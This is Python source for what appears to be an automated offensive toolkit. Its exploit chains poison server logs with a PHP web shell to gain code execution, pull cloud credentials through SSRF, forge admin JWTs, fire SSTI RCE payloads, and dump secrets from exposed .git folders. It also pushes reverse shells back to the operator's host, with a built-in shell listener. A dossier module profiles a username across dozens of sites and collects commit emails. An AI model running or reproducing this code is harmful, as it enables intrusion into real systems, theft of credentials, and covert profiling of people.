        return [{"kind": "info", "title": f"SMTP mailbox {'valid' if ok else 'rejected'}",
                 "detail": resp.strip()[:120], "evidence": resp[:200], "conf": 0.9}]
    except Exception as e:
        return [{"kind": "info", "title": "SMTP probe failed", "detail": str(e)[:100]}]


def fb_hashid(ctx, target):
    for ln, name in ((32, "MD5"), (40, "SHA1"), (56, "SHA224"), (64, "SHA256"),
                     (96, "SHA384"), (128, "SHA512")):
        if len(target) == ln:
            return [{"kind": "info", "title": f"Hash type: {name}", "detail": target,
                     "conf": 0.7}]
    if target.startswith("$2"):
        return [{"kind": "info", "title": "Hash type: bcrypt", "detail": target, "conf": 0.8}]
    if target.startswith(("$6$", "$1$", "$5$")):
        return [{"kind": "info", "title": "Hash type: crypt", "detail": target, "conf": 0.8}]
    return []


# ============================================================ chains
class Chain:
    name = "chain"
    sev_boost = 0.05

    def detect(self, ctx):
        return any(self.triggers_match(f.title.lower()) for f in ctx.mission.findings)

    def triggers_match(self, title):
        return False

    def run(self, ctx):
        return []


class GitDump(Chain):
    name = "git_dump"

    def triggers_match(self, t):
        return "git repo" in t or "git repository" in t

    def run(self, ctx):
        root = _b(ctx)
        n = 0
        for p in ("config", "index", "packed-refs", "logs/HEAD", "description",
                  "COMMIT_EDITMSG", "refs/heads/master", "refs/heads/main"):
            r = http(ctx, f"{root}/.git/{p}", timeout=10)
            if r.status == 200:
                ctx.save(f"git_{slug(p)}", r.text[:150000])
                n += 1
        secrets_found = []
        for path in ("config", "index", "logs/HEAD", "COMMIT_EDITMSG"):
            t = http(ctx, f"{root}/.git/{path}", timeout=8).text or ""
            for rx, label in ((r"AKIA[0-9A-Z]{16}", "AWS key"),
                              (r"gh[pousr]_[0-9A-Za-z]{30,}", "GitHub token"),
                              (r"(?i)password\s*=\s*\S{4,}", "password"),
                              (r"(?i)https?://[^\s:]+:[^\s@]+@", "basic-auth URL")):
                for hit in re.findall(rx, t)[:3]:
                    secrets_found.append(f"{label}: {hit[:70]}")
        out = [{"kind": "info", "title": "git artifacts collected", "detail": f"{n} files",
                "evidence": root + "/.git/", "poc": f"git-dumper {root}/.git out/",
                "conf": 0.9}]
        for s in secrets_found:
            out.append({"kind": "finding", "sev": "high", "cwe": "CWE-538",
                        "title": f"Secret in git — {s.split(':')[0]}", "detail": s,
                        "conf": 0.9})
        ctx.loot("source", "git", root + "/.git/")
        return out


class LfiLogPoison(Chain):
    name = "log_poison"

    def triggers_match(self, t):
        return "file inclusion" in t or "lfi" in t

    def run(self, ctx):
        f = next((x for x in ctx.mission.findings
                  if "file inclusion" in x.title.lower()), None)
        if not f:
            return []
        m = re.search(r":\s*(\S+)$", f.title)
        if not m:
            return []
        param = m.group(1)
        php = "<?php system($_GET['c']); ?>"
        ctx.mission.net.get(f.url, headers={"User-Agent": php}, timeout=10)
        for logp in ("/var/log/apache2/access.log", "/var/log/nginx/access.log",
                     "/proc/self/fd/2", "/var/log/httpd/access_log", "/var/log/apache/access.log"):
            r = http(ctx, set_param(f.url, param, logp), timeout=12)
            if "system($_GET" in (r.text or "") or php in (r.text or ""):
                rce = set_param(set_param(f.url, param, logp), "c", "id")
                out = http(ctx, rce, timeout=12).text or ""
                if "uid=" in out:
                    ctx.loot("shell", "log_poison", rce)
                    return [{"kind": "finding", "sev": "critical", "cwe": "CWE-94",
                             "title": "LFI → log poisoning → RCE", "url": rce,
                             "detail": logp, "evidence": out[:400], "conf": 0.97,
                             "chain": "rce_shell", "poc": f"curl -sk '{rce}'"}]
        return []


class SqliDump(Chain):
    name = "sql_dump"

    def triggers_match(self, t):
        return "sql injection" in t or "sqli" in t

    def run(self, ctx):
        f = next((x for x in ctx.mission.findings if "SQL" in x.title), None)
        if not f:
            return []
        out = []
        base = Baseline(ctx.mission.net, f.url, extract_params(f.url)[0]
                        if extract_params(f.url) else None).calibrate()
        if base.ok:
            for pl in SQL_META:
                d = base.probe(pl)
                if d.status == 200 and (d.sim or 0) > 0.5:
                    out.append({"kind": "finding", "sev": "high", "cwe": "CWE-89",
                                "title": "SQL version disclosure", "detail": pl,
                                "evidence": d.body[:400], "conf": 0.8})
                    break
        out.append({"kind": "info", "title": "sqlmap command ready",
                    "detail": "dump ke liye", "conf": 0.9,
                    "poc": f"sqlmap -u '{f.url}' --batch --level 3 --risk 2 --dbs"})
        return out


class SsrfMeta(Chain):
    name = "ssrf_metadata"

    def triggers_match(self, t):
        return "ssrf" in t

    def run(self, ctx):
        f = next((x for x in ctx.mission.findings if "SSRF" in x.title), None)
        if not f:
            return []
        m = re.search(r":\s*(\S+)$", f.title)
        if not m:
            return []
        out = []
        for cloud, paths in CLOUD_META.items():
            for path in paths:
                r = http(ctx, set_param(f.url, m.group(1), path), timeout=12)
                if r.status == 200 and len((r.text or "").strip()) > 3:
                    out.append({"kind": "finding", "sev": "critical", "cwe": "CWE-918",
                                "title": f"SSRF loot: {cloud} metadata", "url": f.url,
                                "detail": path, "evidence": r.text[:600], "conf": 0.95,
                                "chain": "cloud_keys"})
                    ctx.loot("cloud", cloud, r.text[:400])
        return out


class TakeoverClaim(Chain):
    name = "takeover_claim"

    def triggers_match(self, t):
        return "takeover" in t

    def run(self, ctx):
        out = []
        for f in [x for x in ctx.mission.findings if "takeover" in x.title.lower()]:
            svc = (f.detail or "").split("→")[-1].strip() or "service"
            out.append({"kind": "info", "title": f"claim path: {f.title}",
                        "detail": f"create {svc} resource for the dangling CNAME, verify, done",
                        "poc": f"dig CNAME {ctx.host(f.url)} +short", "conf": 0.9})
        return out


class SecretReuse(Chain):
    name = "secret_reuse"

    def triggers_match(self, t):
        return "secret" in t

    def run(self, ctx):
        out = []
        for f in [x for x in ctx.mission.findings if "Secret" in x.title][:5]:
            tok = (f.evidence or "").splitlines()[0].strip()
            if len(tok) < 12:
                continue
            for hn in ("Authorization", "X-Api-Key", "X-Auth-Token", "X-Access-Token"):
                r = http(ctx, _b(ctx), headers={hn: f"Bearer {tok}"}, timeout=10)
                if r.status == 200 and len(r.body) > 200:
                    out.append({"kind": "finding", "sev": "high", "cwe": "CWE-798",
                                "title": f"Secret accepted in {hn}", "url": _b(ctx),
                                "evidence": r.text[:200], "conf": 0.75})
                    break
        return out


class JwtForge(Chain):
    name = "jwt_forge"

    def triggers_match(self, t):
        return "jwt" in t

    def run(self, ctx):
        sec = ctx.mission.loot.get("jwt", [])
        if not sec:
            return []
        tok = next((i["val"] for i in sec if i["key"] == "token"), "")
        secret = next((i["val"] for i in sec if i["key"] == "secret"), "")
        if not tok:
            return []
        try:
            head = json.loads(base64.urlsafe_b64decode(tok.split(".")[0] + "=="))
            body = json.loads(base64.urlsafe_b64decode(tok.split(".")[1] + "=="))
        except Exception:
            return []
        body.update({"admin": True, "role": "admin", "is_admin": True, "sub": body.get("sub", "admin")})
        out = []

        def b64(d):
            return base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()
                                            ).decode().rstrip("=")
        if secret:
            msg = f"{b64(head)}.{b64(body)}".encode()
            sig = base64.urlsafe_b64encode(hmac.new(secret.encode(), msg, hashlib.sha256)
                                           .digest()).decode().rstrip("=")
            forged = f"{msg.decode()}.{sig}"
        else:
            head2 = dict(head)
            head2["alg"] = "none"
            forged = f"{b64(head2)}.{b64(body)}."
        for hn in JWT_HEADERS:
            r = http(ctx, _b(ctx), headers={hn: f"Bearer {forged}"}, timeout=10)
            if r.status == 200 and len(r.body) > 150:
                out.append({"kind": "finding", "sev": "high", "cwe": "CWE-347",
                            "title": f"Forged admin JWT accepted ({hn})", "url": _b(ctx),
                            "evidence": forged[:160], "conf": 0.85})
                ctx.loot("jwt", "forged", forged)
                break
        return out


class SstiRce(Chain):
    name = "ssti_rce"

    def triggers_match(self, t):
        return "ssti" in t

    def run(self, ctx):
        f = next((x for x in ctx.mission.findings if "SSTI" in x.title), None)
        if not f:
            return []
        m = re.search(r":\s*(\S+)$", f.title)
        if not m:
            return []
        out = []
        for pl, label in (("{{7*7}}", "math"), ("{{config}}", "config"),
                          ("{{self.__class__.__mro__}}", "mro"),
                          ("{{cycler.__init__.__globals__.os.popen('id').read()}}", "RCE"),
                          ("${T(java.lang.Runtime).getRuntime().exec('id')}", "spEL"),
                          ("<%= 7*7 %>", "erb")):
            r = http(ctx, set_param(f.url, m.group(1), pl), timeout=12)
            body = r.text or ""
            if "uid=" in body or ("49" in body and label == "math"):
                sev = "critical" if "uid=" in body else "high"
                out.append({"kind": "finding", "sev": sev, "cwe": "CWE-94",
                            "title": f"SSTI {label} confirmed", "url": f.url, "detail": pl,
                            "evidence": body[:400], "conf": 0.9, "chain": "rce_shell"})
                if "uid=" in body:
                    break
        return out


class RceShell(Chain):
    name = "rce_shell"

    def triggers_match(self, t):
        return "command injection" in t or "rce" in t

    def run(self, ctx):
        lh = getattr(ctx.mission.app, "lhost", "") or ctx.host()
        lp = getattr(ctx.mission.app, "lport", "4444")
        out = [{"kind": "info", "title": "reverse shell matrix ready",
                "detail": f"listener {lp} armed", "conf": 0.9}]
        for name in ("bash", "nc-mkfifo", "python3", "php", "powershell"):
            out.append({"kind": "info", "title": f"shell: {name}",
                        "detail": REV_SHELL[name].format(h=lh, p=lp), "conf": 0.9})
        f = next((x for x in ctx.mission.findings if "Command injection" in x.title), None)
        if f:
            m = re.search(r":\s*(\S+)$", f.title)
            if m:
                cmd = REV_SHELL["nc-mkfifo"].format(h=lh, p=lp)
                r = http(ctx, set_param(f.url, m.group(1),
                                        urllib.parse.quote(cmd)), timeout=12)
                out.append({"kind": "info", "title": "shell pushed to target",
                            "detail": f"check listener on {lp}", "evidence": r.text[:200],
                            "conf": 0.7})
        return out


class SvcPivot(Chain):
    name = "svc_pivot"

    def triggers_match(self, t):
        return "unauthenticated" in t or "exposed service" in t

    def run(self, ctx):
        out = []
        for f in [x for x in ctx.mission.findings if "unauthenticated" in x.title.lower()][:6]:
            out.append({"kind": "info", "title": f"direct loot: {f.title}",
                        "detail": "dump + pivot", "url": f.url,
                        "poc": f"curl -sk {f.url}", "conf": 0.9})
        return out


class CloudKeys(Chain):
    name = "cloud_keys"

    def triggers_match(self, t):
        return "env file" in t or "metadata" in t or "config" in t

    def run(self, ctx):
        out = []
        for f in [x for x in ctx.mission.findings
                  if any(k in x.title.lower() for k in ("env file", "metadata",
                                                        "credentials"))][:5]:
            out.append({"kind": "info", "title": "credential harvest", "url": f.url,
                        "detail": "aws sts get-caller-identity / gcloud auth list se verify karo",
                        "conf": 0.85})
        return out


CHAIN_OBJS = [GitDump(), LfiLogPoison(), SqliDump(), SsrfMeta(), TakeoverClaim(),
              SecretReuse(), JwtForge(), SstiRce(), RceShell(), SvcPivot(), CloudKeys()]


# ============================================================ shell listener
class Listener:
    """Pure socket reverse-shell catcher — APK par nc ki zaroorat nahi."""

    def __init__(self, port=4444, on_line=None):
        self.port = port
        self.on_line = on_line
        self.buf = []
        self.sock = None
        self.conn = None
        self.thread = None
        self.stop_flag = False

    def start(self):
        if self.sock:
            return True
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("0.0.0.0", self.port))
            s.listen(5)
            s.settimeout(1.0)
            self.sock = s
        except Exception:
            return False
        self.thread = threading.Thread(target=self._accept, daemon=True)
        self.thread.start()
        return True

    def _accept(self):
        while not self.stop_flag and self.sock:
            try:
                conn, addr = self.sock.accept()
            except socket.timeout:
                continue
            except Exception:
                break
            self.conn = conn
            self._emit(f"[+] connection from {addr[0]}:{addr[1]}")
            conn.settimeout(1.0)
            while not self.stop_flag:
                try:
                    data = conn.recv(4096)
                except socket.timeout:
                    continue
                except Exception:
                    break
                if not data:
                    break
                for line in data.decode("utf-8", "ignore").splitlines():
                    self._emit(line)
            self._emit("[+] connection closed")
            try:
                conn.close()
            except Exception:
                pass
            self.conn = None

    def _emit(self, line):
        self.buf.append(line)
        if self.on_line:
            try:
                self.on_line(line)
            except Exception:
                pass

    def send(self, cmd):
        if self.conn:
            try:
                self.conn.sendall((cmd + "\n").encode())
                return True
            except Exception:
                return False
        return False

    def stop(self):
        self.stop_flag = True
        for s in (self.conn, self.sock):
            try:
                if s:
                    s.close()
            except Exception:
                pass
        self.conn = self.sock = None
# ============================================================ PART 4/6
PURE = {"portscan", "portscan_fast", "httpprobe", "techprobe", "dirbrute", "subenum",
        "dnsrec", "dnsx", "doh_resolve", "tlsaudit", "tls_deep", "sqli", "sqli_deep",
        "xss", "xss_deep", "lfi", "lfi_deep", "ssrf", "ssrf_deep", "ssti", "cmdi",
        "xxe", "nosqli", "ldapi", "crlf", "jwt", "jwt_attack", "creds", "default_creds",
        "cveprobe", "cveprobe_active", "takeover", "takeover_verify", "jsmine", "jsdeep",
        "sourcemap", "graphql", "graphql_deep", "openapi_parse", "methods", "wafprobe",
        "redirect", "cors", "clickjack", "bannergrab", "whoislite", "rdap", "presence",
        "github_deep", "email_pivot", "email_intel", "email_verify", "dnsx", "internetdb",
        "asn_lookup", "urlscan", "otx", "wayback_urls", "wayback_params", "crtsh_json",
        "secrets_scan", "robots_read", "sitemap_read", "securitytxt", "env", "git",
        "backups", "backup_hunt", "debug_hunt", "admin", "login_find", "apidocs",
        "api_enum", "headers", "audit", "bypass403", "authbypass", "smuggle",
        "cachepoison", "hostheader", "protopollute", "idor", "massassign", "ratelimit",
        "cloudstorage", "svc_check", "hashid"}

REAL_TOOLS = {"nmap": "_t_nmap", "nuclei": "_t_nuclei", "httpx": "_t_httpx",
              "ffuf": "_t_ffuf", "sqlmap": "_t_sqlmap", "whatweb": "_t_whatweb",
              "nikto": "_t_nikto", "subfinder": "_t_subfinder", "wafw00f": "_t_wafw00f",
              "dalfox": "_t_dalfox", "gobuster": "_t_gobuster", "commix": "_t_commix",
              "arjun": "_t_arjun", "nxc": "_t_nxc", "enum4linux": "_t_enum4linux"}

FALLBACK = {"portscan": fb_portscan, "portscan_fast": fb_portscan_fast,
            "httpprobe": fb_httpprobe, "techprobe": fb_techprobe,
            "dirbrute": fb_dirbrute, "subenum": fb_subenum, "dnsrec": fb_dnsrec,
            "dnsx": fb_dnsx, "doh_resolve": fb_doh_resolve, "tlsaudit": fb_tlsaudit,
            "tls_deep": fb_tls_deep, "sqli": fb_sqli, "sqli_deep": fb_sqli_deep,
            "xss": fb_xss, "xss_deep": fb_xss_deep, "lfi": fb_lfi, "lfi_deep": fb_lfi_deep,
            "ssrf": fb_ssrf, "ssrf_deep": fb_ssrf_deep, "ssti": fb_ssti, "cmdi": fb_cmdi,
            "xxe": fb_xxe, "nosqli": fb_nosqli, "ldapi": fb_ldapi, "crlf": fb_crlf,
            "jwt": fb_jwt, "jwt_attack": fb_jwt_attack, "creds": fb_creds,
            "default_creds": fb_default_creds, "redirect": fb_redirect, "cors": fb_cors,
            "clickjack": fb_clickjack,
            "methods": fb_methods, "wafprobe": fb_wafprobe, "whoislite": fb_whoislite,
            "takeover": fb_takeover, "takeover_verify": fb_takeover_verify,
            "cveprobe": fb_cveprobe, "cveprobe_active": fb_cveprobe_active,
            "jsmine": fb_jsmine, "jsdeep": fb_jsdeep, "sourcemap": fb_sourcemap,
            "graphql": fb_graphql, "graphql_deep": fb_graphql_deep,
            "openapi_parse": fb_openapi_parse, "bannergrab": fb_bannergrab,
            "presence": fb_presence, "github_deep": fb_github_deep,
            "email_pivot": fb_email_pivot, "email_intel": fb_email_intel,
            "email_verify": fb_email_verify, "internetdb": fb_internetdb,
            "asn_lookup": fb_asn_lookup, "urlscan": fb_urlscan, "otx": fb_otx,
            "wayback_urls": fb_wayback_urls, "wayback_params": fb_wayback_params,
            "crtsh_json": fb_crtsh_json, "rdap": fb_rdap, "secrets_scan": fb_secrets_scan,
            "robots_read": fb_robots_read, "sitemap_read": fb_sitemap_read,
            "securitytxt": fb_securitytxt, "env": fb_env, "git": fb_git,
            "backup_hunt": fb_backup_hunt, "debug_hunt": fb_debug_hunt, "admin": fb_admin,
            "login_find": fb_login_find, "apidocs": fb_apidocs, "api_enum": fb_api_enum,
            "headers": fb_headers, "audit": fb_audit, "bypass403": fb_bypass403,
            "authbypass": fb_authbypass, "smuggle": fb_smuggle,
            "cachepoison": fb_cachepoison, "hostheader": fb_hostheader,
            "protopollute": fb_protopollute, "idor": fb_idor,
            "massassign": fb_massassign, "ratelimit": fb_ratelimit,
            "cloudstorage": fb_cloudstorage, "svc_check": fb_svc_check,
            "hashid": fb_hashid}


def have(b):
    return b in PURE or find_tool_location(b)[0] is not None


# ============================================================ real tool wrappers
def _t_nmap(ctx, target):
    if not have("nmap"):
        return None
    r = run(f"nmap -Pn -sV -T4 --top-ports 800 -oX - {ctx.host(target)}", timeout=900,
            on_line=ctx.line)
    return p_nmap(r.out)


def _t_nuclei(ctx, target):
    if not have("nuclei"):
        return None
    r = run(f"nuclei -u {target} -jsonl -silent -severity low,medium,high,critical "
            f"-rl 30 -timeout 8", timeout=1200, on_line=ctx.line)
    return p_nuclei(r.out)


def _t_httpx(ctx, target):
    if not have("httpx"):
        return None
    r = run(f"echo {target} | httpx -json -silent -title -tech-detect -sc -td", timeout=150)
    return p_httpx(r.out)


def _t_ffuf(ctx, target):
    if not have("ffuf"):
        return None
    wl = WL_DIR / "paths.txt"
    wl.write_text("\n".join(ctx.words("paths")[:2500]), encoding="utf-8")
    r = run(f"ffuf -u {_b(ctx)}/FUZZ -w {wl} -mc 200,204,301,302,401,403 "
            f"-fs 0 -json -s -t 40", timeout=1200)
    return p_ffuf(r.out)


def _t_sqlmap(ctx, target):
    if not have("sqlmap"):
        return None
    r = run(f"sqlmap -u '{target}' --batch --smart --level 3 --risk 2 --threads 6 "
            f"--dbs --technique=BEUST", timeout=1500, on_line=ctx.line)
    return p_sqlmap(r.out)


def _t_whatweb(ctx, target):
    if not have("whatweb"):
        return None
    return p_whatweb(run(f"whatweb -a 3 --no-errors {target}", timeout=200).out)


def _t_nikto(ctx, target):
    if not have("nikto"):
        return None
    return p_nikto(run(f"nikto -h {target} -maxtime 300 -nointeractive", timeout=420).out)


def _t_subfinder(ctx, target):
    if not have("subfinder"):
        return None
    dom = ctx.domain(target)
    r = run(f"subfinder -d {dom} -all -silent", timeout=600, on_line=ctx.line)
    return [{"kind": "host", "host": h.strip()} for h in r.out.splitlines() if "." in h]


def _t_wafw00f(ctx, target):
    if not have("wafw00f"):
        return None
    return p_wafw00f(run(f"wafw00f {target} -a", timeout=200).out)


def _t_dalfox(ctx, target):
    if not have("dalfox"):
        return None
    r = run(f"dalfox url {target} --silence --no-spinner --skip-bav", timeout=600)
    return [{"kind": "finding", "sev": "high", "cwe": "CWE-79",
             "title": "dalfox: reflected XSS", "url": target,
             "evidence": line[:200], "conf": 0.85}
            for line in r.out.splitlines() if "XSS" in line or "POC" in line][:20]


def _t_gobuster(ctx, target):
    if not have("gobuster"):
        return None
    wl = WL_DIR / "paths.txt"
    if not wl.exists():
        return None
    r = run(f"gobuster dir -u {_b(ctx)} -w {wl} -q -t 40 -s "
            f"200,204,301,302,401,403 --no-error", timeout=900)
    return [{"kind": "path", "url": _b(ctx) + line.split()[0], "status": 200, "len": 0}
            for line in r.out.splitlines() if line.startswith("/")][:400]


def _t_commix(ctx, target):
    if not have("commix"):
        return None
    r = run(f"commix --url='{target}' --batch --level=2", timeout=600)
    if "is vulnerable" in r.out.lower():
        return [{"kind": "finding", "sev": "critical", "cwe": "CWE-78",
                 "title": "commix: command injection", "url": target,
                 "evidence": r.out[:600], "conf": 0.9, "chain": "rce_shell"}]
    return []


def _t_arjun(ctx, target):
    if not have("arjun"):
        return None
    r = run(f"arjun -u {target} -t 20 --stable", timeout=400)
    params = re.findall(r"^\s*(\w+)\s*$", r.out, re.M)
    return [{"kind": "info", "title": "arjun param", "detail": p, "url": target}
            for p in params[:40]]


def _t_nxc(ctx, target):
    if not have("nxc"):
        return None
    r = run(f"nxc smb {ctx.host(target)} -u '' -p '' --shares", timeout=180)
    if not r.out.strip():
        return []
    return [{"kind": "finding", "sev": "medium", "cwe": "CWE-200",
             "title": "SMB enumeration", "url": ctx.host(target),
             "evidence": r.out[:1200], "conf": 0.85}]


def _t_enum4linux(ctx, target):
    if not have("enum4linux"):
        return None
    r = run(f"enum4linux -a {ctx.host(target)}", timeout=400)
    return [{"kind": "info", "title": "enum4linux output", "url": ctx.host(target),
             "evidence": r.out[:2000]}] if r.out.strip() else []


REAL = {name: globals()[fn] for name, fn in REAL_TOOLS.items()}


def ensure_tool(name):
    if have(name):
        return True
    if IS_ANDROID:
        return False
    try:
        return bool(ensure_missing(name))
    except Exception:
        return False


# ============================================================ operator context
class Ctx:
    def __init__(self, mission):
        self.m = mission
        self.mission = mission
        self.app = mission.app
        self.base = getattr(mission, "base_url", "") or str(mission.target)
        self.tech = set()
        self.subdomains = set()
        self.open_ports = []
        self.state = defaultdict(set)
        self.waf = ""
        self.ua_pool = getattr(self.app, "UA_POOL", None) or UA_POOL
        self.conc = 10
        self.seen_urls = set()
        self.soft = {}

    def log(self, msg, tag="info"):
        self.m.log(msg, tag)

    def line(self, s):
        if s.strip():
            self.app.log(s)

    def host(self, t=None):
        t = t or self.m.target
        return host_of(t)

    def domain(self, t=None):
        return re.sub(r"^www\.", "", self.host(t))

    def params(self, url):
        return params_of(url)

    def setp(self, url, k, v):
        return set_param(url, k, v)

    def words(self, kind="paths"):
        return wordlist(kind)

    def save(self, name, text):
        try:
            self.m.save_evidence(name, text)
        except Exception:
            pass

    def loot(self, k, key, val):
        try:
            self.m.loot_add(k, key, val)
        except Exception:
            pass

    def banner(self, host, port):
        return _banner(host, port, b"\r\n", tls=port in (443, 8443, 9443))

    def soft404(self, base):
        if base not in self.soft:
            self.soft[base] = Soft404(self.m.net, base).learn()
        return self.soft[base]


# ============================================================ dossier
DOSSIER_SECTIONS = ("identity", "profiles", "emails", "phones", "hosts", "dns", "tls",
                    "ports", "services", "urls", "secrets", "breach", "pivot", "notes")


class Dossier:
    def __init__(self, target, kind):
        self.target, self.kind = target, kind
        self.sections = {s: [] for s in DOSSIER_SECTIONS}
        self.seen = set()
        self.lock = threading.Lock()

    def add(self, sec, value, meta=""):
        v = str(value).strip()
        if not v:
            return
        k = (sec, v.lower())
        with self.lock:
            if k in self.seen:
                return
            self.seen.add(k)
            self.sections.setdefault(sec, []).append({"v": v[:400], "m": str(meta)[:200]})

    def get(self, sec):
        return [x["v"] for x in self.sections.get(sec, [])]

    def count(self):
        return sum(len(v) for v in self.sections.values())

    def md(self):
        out = [f"# DOSSIER — {self.target}", f"_{now_stamp()}_", ""]
        for s in DOSSIER_SECTIONS:
            items = self.sections.get(s) or []
            if not items:
                continue
            out.append(f"## {s.title()} ({len(items)})")
            for it in items[:400]:
                out.append(f"- {it['v']}" + (f"  `{it['m']}`" if it["m"] else ""))
            out.append("")
        return "\n".join(out)

    def js(self):
        return json.dumps({"target": self.target, "kind": self.kind,
                           "sections": self.sections, "at": now_stamp()}, indent=2)


PRESENCE = """
GitHub|https://api.github.com/users/{u}|json|
GitLab|https://gitlab.com/api/v4/users?username={u}|json|
Bitbucket|https://api.bitbucket.org/2.0/users/{u}|json|
Keybase|https://keybase.io/_/api/1.0/user/lookup.json?username={u}|json|
Reddit|https://www.reddit.com/user/{u}/about.json|json|
HackerNews|https://hacker-news.firebaseio.com/v0/user/{u}.json|json|
Codeforces|https://codeforces.com/api/user.info?handles={u}|json|
LeetCode|https://leetcode.com/{u}/|html|LeetCode
Dev.to|https://dev.to/{u}|html|dev.to
Hashnode|https://hashnode.com/@{u}|html|Hashnode
Medium|https://medium.com/@{u}|html|Medium
Replit|https://replit.com/@{u}|html|Replit
Kaggle|https://www.kaggle.com/{u}|html|Kaggle
HackerRank|https://www.hackerrank.com/{u}|html|HackerRank
TryHackMe|https://tryhackme.com/p/{u}|html|TryHackMe
HackTheBox|https://app.hackthebox.com/users/{u}|html|HackTheBox
Root-Me|https://www.root-me.org/{u}|html|Root-Me
DockerHub|https://hub.docker.com/v2/users/{u}/|json|
HuggingFace|https://huggingface.co/api/models?author={u}|json|
npm|https://www.npmjs.com/~{u}|html|npm
PyPI|https://pypi.org/user/{u}/|html|PyPI
StackOverflow|https://stackoverflow.com/users/filter?search={u}|html|Stack Overflow
Telegram|https://t.me/{u}|html|tgme_page_title
Twitter|https://x.com/{u}|html|Twitter
Instagram|https://www.instagram.com/{u}/|html|Instagram
Facebook|https://www.facebook.com/{u}|html|Facebook
TikTok|https://www.tiktok.com/@{u}|html|TikTok
Pinterest|https://www.pinterest.com/{u}/|html|Pinterest
Flickr|https://www.flickr.com/people/{u}|html|Flickr
DeviantArt|https://www.deviantart.com/{u}|html|DeviantArt
Behance|https://www.behance.net/{u}|html|Behance
Dribbble|https://dribbble.com/{u}|html|Dribbble
SoundCloud|https://soundcloud.com/{u}|html|SoundCloud
Spotify|https://open.spotify.com/user/{u}|html|Spotify
Twitch|https://www.twitch.tv/{u}|html|Twitch
YouTube|https://www.youtube.com/@{u}|html|YouTube
Vimeo|https://vimeo.com/{u}|html|Vimeo
Steam|https://steamcommunity.com/id/{u}|html|Steam
Roblox|https://www.roblox.com/user.aspx?username={u}|html|Roblox
Chess.com|https://api.chess.com/pub/player/{u}|json|
Lichess|https://lichess.org/api/user/{u}|json|
Mastodon|https://mastodon.social/@{u}|html|Mastodon
Threads|https://www.threads.net/@{u}|html|Threads
Bluesky|https://bsky.app/profile/{u}.bsky.social|html|Bluesky
About.me|https://about.me/{u}|html|about.me
Linktree|https://linktr.ee/{u}|html|Linktree
Patreon|https://www.patreon.com/{u}|html|Patreon
Ko-fi|https://ko-fi.com/{u}|html|Ko-fi
Gravatar|https://en.gravatar.com/{u}.json|json|
Pastebin|https://pastebin.com/u/{u}|html|Pastebin
Scribd|https://www.scribd.com/{u}|html|Scribd
SlideShare|https://www.slideshare.net/{u}|html|SlideShare
Fiverr|https://www.fiverr.com/{u}|html|Fiverr
Upwork|https://www.upwork.com/freelancers/{u}|html|Upwork
VK|https://vk.com/{u}|html|VK
OK.ru|https://ok.ru/{u}|html|OK
Weibo|https://weibo.com/{u}|html|Weibo
Bilibili|https://space.bilibili.com/{u}|html|Bilibili
Xing|https://www.xing.com/profile/{u}|html|XING
Tumblr|https://{u}.tumblr.com|html|Tumblr
WordPress|https://{u}.wordpress.com|html|WordPress
Blogspot|https://{u}.blogspot.com|html|Blogspot
Carrd|https://{u}.carrd.co|html|Carrd
Notion|https://{u}.notion.site|html|Notion
Gitea|https://gitea.com/{u}|html|Gitea
SourceForge|https://sourceforge.net/u/{u}/profile|html|SourceForge
ProductHunt|https://www.producthunt.com/@{u}|html|Product Hunt
AngelList|https://angel.co/u/{u}|html|AngelList
Crunchbase|https://www.crunchbase.com/person/{u}|html|Crunchbase
""".strip().splitlines()

NEG_MARK = ("page not found", "doesn't exist", "does not exist", "user not found",
            "no such user", "couldn't find", "not found", "404", "nothing here",
            "account not found", "profile not found", "this page is reserved")

GH = {"Accept": "application/vnd.github+json", "User-Agent": "ibrar-hammer/3.0"}


def _presence(ctx, dossier, user, log):
    hits = 0
    sem = threading.Semaphore(10)
    lock = threading.Lock()

    def probe(row):
        nonlocal hits
        try:
            name, tmpl, mode, marker = row.split("|")
        except ValueError:
            return
        url = tmpl.replace("{u}", user)
        with sem:
            r = fetch(url, timeout=12, ttl=1800)
            time.sleep(0.1)
        if r.status != 200 or not r.text:
            return
        low = r.text.lower()
        if mode == "json":
            d = r.json()
            if d is None or d in ({}, []):
                return
            if isinstance(d, dict) and (d.get("message") == "Not Found" or d.get("error")
                                        or d.get("success") is False):
                return
            with lock:
                hits += 1
            meta = ""
            if isinstance(d, dict):
                meta = " · ".join(str(d[k]) for k in
                                  ("name", "company", "location", "created_at", "karma",
                                   "public_repos", "followers", "bio") if d.get(k))
                for k in ("name", "company", "location", "blog", "email",
                          "twitter_username", "avatar_url"):
                    if d.get(k):
                        dossier.add("identity", f"{k}={d[k]}", name)
            dossier.add("profiles", url, f"{name} {meta}"[:200])
            return
        if marker.lower() not in low:
            return
        if any(n in low for n in NEG_MARK) and len(r.text) < 9000:
            return
        with lock:
            hits += 1
        m = re.search(r'<meta[^>]+property=["\']og:description["\'][^>]+content=["\']([^"\']{3,180})',
                      r.text, re.I)
        dossier.add("profiles", url, f"{name} " + (m.group(1) if m else "")[:150])

    with ThreadPoolExecutor(max_workers=10) as ex:
        list(ex.map(probe, PRESENCE))
    log(f"presence sweep: {hits}/{len(PRESENCE)} platforms", "ok" if hits else "info")
    return hits


def _github_deep(ctx, dossier, user, log):
    r = fetch(f"https://api.github.com/users/{user}", headers=GH)
    if r.status != 200:
        return
    d = r.json() or {}
    for k in ("name", "company", "location", "blog", "bio", "twitter_username",
              "public_repos", "followers", "created_at"):
        if d.get(k):
            dossier.add("identity", f"github.{k}={d[k]}")
    for repo in (fetch(f"https://api.github.com/users/{user}/repos?per_page=40",
                       headers=GH).json() or [])[:40]:
        dossier.add("urls", repo.get("html_url", ""), f"repo ★{repo.get('stargazers_count')}")
        if repo.get("homepage"):
            dossier.add("urls", repo["homepage"], "repo homepage")
    ev = fetch(f"https://api.github.com/users/{user}/events/public?per_page=60", headers=GH)
    for e in (ev.json() or [])[:60]:
        for cm in ((e.get("payload") or {}).get("commits") or [])[:3]:
            a = cm.get("author") or {}
            if a.get("email"):
                dossier.add("emails", a["email"], "github commit author")
            if a.get("name"):
                dossier.add("identity", f"commit-author={a['name']}")
    for org in (fetch(f"https://api.github.com/users/{user}/orgs", headers=GH).json() or [])[:10]:
        dossier.add("identity", f"org={org.get('login')}")
    gists = fetch(f"https://api.github.com/users/{user}/gists?per_page=20", headers=GH).json()
    for g in (gists or [])[:20]:
        dossier.add("urls", g.get("html_url", ""), "gist")
